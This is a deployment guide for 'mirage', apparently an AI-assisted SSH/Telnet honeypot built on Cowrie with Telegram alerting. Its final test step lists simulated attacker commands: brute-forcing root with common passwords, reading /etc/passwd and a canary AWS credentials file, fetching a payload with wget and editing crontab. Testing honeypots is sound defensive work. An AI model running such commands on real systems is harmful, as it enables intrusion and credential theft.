# DEPLOYMENT.md — Step-by-step deployment guide

# Author: 4f4d

This guide assumes a **fresh Ubuntu 22.04** machine with no pre-installed tools.
Run every command exactly as written. Each section builds on the previous one.

---

## Prerequisites

- Ubuntu 22.04 LTS (VPS, VM, or bare metal)
- At least 2 vCPU, 4 GB RAM, 20 GB disk
- Root or sudo access
- A static/known IP address
- A Telegram account (for alerts — optional but recommended)

---

## Step 1: Initial system update

```bash
sudo apt update && sudo apt upgrade -y
sudo apt install -y git curl wget ufw netcat-openbsd uuid-runtime
```

---

## Step 2: Move your real SSH to port 2222

**Do this before anything else.** Once port 22 is taken by the honeypot,
you need a different port to manage the server.

```bash
# Edit sshd config
sudo sed -i 's/#Port 22/Port 2222/' /etc/ssh/sshd_config
sudo sed -i 's/^Port 22$/Port 2222/' /etc/ssh/sshd_config

# Restart SSH (your current session stays alive)
sudo systemctl restart sshd

# Open a NEW terminal and verify you can connect on 2222 BEFORE closing this one
# ssh -p 2222 user@YOUR_SERVER_IP
```

---

## Step 3: Install Docker and Docker Compose

```bash
# Add Docker's GPG key and repo
sudo apt install -y ca-certificates gnupg
sudo install -m 0755 -d /etc/apt/keyrings
curl -fsSL https://download.docker.com/linux/ubuntu/gpg \
  | sudo gpg --dearmor -o /etc/apt/keyrings/docker.gpg
echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.gpg] \
  https://download.docker.com/linux/ubuntu $(. /etc/os-release && echo $VERSION_CODENAME) stable" \
  | sudo tee /etc/apt/sources.list.d/docker.list

# Install
sudo apt update
sudo apt install -y docker-ce docker-ce-cli containerd.io docker-buildx-plugin docker-compose-plugin

# Allow current user to run Docker without sudo
sudo usermod -aG docker $USER
newgrp docker

# Verify
docker --version
docker compose version
```

---

## Step 4: Configure the firewall

```bash
sudo ufw default deny incoming
sudo ufw default allow outgoing

# Your real SSH
sudo ufw allow 2222/tcp comment "real SSH"

# Honeypot surface (intentionally open to attackers)
sudo ufw allow 22/tcp   comment "honeypot SSH"
sudo ufw allow 23/tcp   comment "honeypot Telnet"
sudo ufw allow 80/tcp   comment "honeypot HTTP"
sudo ufw allow 21/tcp   comment "honeypot FTP"
sudo ufw allow 3306/tcp comment "honeypot MySQL"
sudo ufw allow 6379/tcp comment "honeypot Redis"
sudo ufw allow 8080/tcp comment "honeypot admin panel"

# Dashboard and backend: restrict to YOUR IP only
# Replace YOUR_IP with your laptop/home IP
sudo ufw allow from YOUR_IP to any port 3000 comment "dashboard"
sudo ufw allow from YOUR_IP to any port 8000 comment "backend API"

sudo ufw enable
sudo ufw status
```

---

## Step 5: Install Ollama (AI engine)

Ollama runs on the host — not inside Docker — because GPU passthrough adds complexity.

```bash
curl -fsSL https://ollama.ai/install.sh | sh

# Start the service
sudo systemctl enable ollama
sudo systemctl start ollama

# Pull the model (2 GB download)
ollama pull qwen3.5:2b

# Verify
ollama list
# Should show: qwen3.5:2b
```

---

## Step 6: Clone / set up the project

```bash
cd ~
# If using git:
# git clone https://github.com/4f4d/mirage.git

# Or if you copied the files directly, just enter the directory:
cd mirage

# Copy the environment template
cp .env.example .env
```

---

## Step 7: Configure environment variables

```bash
nano .env
```

Fill in:

- `TELEGRAM_TOKEN` — from @BotFather on Telegram (`/newbot`)
- `TELEGRAM_CHAT_ID` — from @userinfobot on Telegram
- Leave everything else as-is for now

---

## Step 8: Build and launch

```bash
cd ~/mirage
make up

# Watch the startup logs
make logs
```

Wait ~60 seconds for all containers to initialise. Then verify:

```bash
make ps
# All 5 containers should show "Up"
```

---

## Step 9: Verify the deployment

```bash
# Run the smoke test
bash tests/smoke_test.sh localhost

# All checks should pass.
# If ports are closed, check: docker compose ps, docker compose logs <service>
```

---

## Step 10: Test the Dormammu Protocol manually

From a separate machine (or your laptop):

```bash
# Brute-force attempt — uses passwords Cowrie accepts
ssh root@YOUR_SERVER_IP
# When prompted, try: admin, password, toor, root, 123456
# One of these will succeed (by design)

# Once inside, run some commands:
whoami
id
cat /etc/passwd
ls /root
cat /root/.aws/credentials    # <-- canary token
wget http://example.com/payload.sh
chmod +x payload.sh
crontab -e
```

Watch the dashboard at `http://YOUR_SERVER_IP:3000` and your Telegram for alerts.

---

## Updating

```bash
cd ~/mirage
git pull          # if using git
make down
make up
```

## Stopping

```bash
make down         # stops containers, keeps volumes (logs preserved)
make clean        # stops containers AND removes volumes (logs deleted)
```
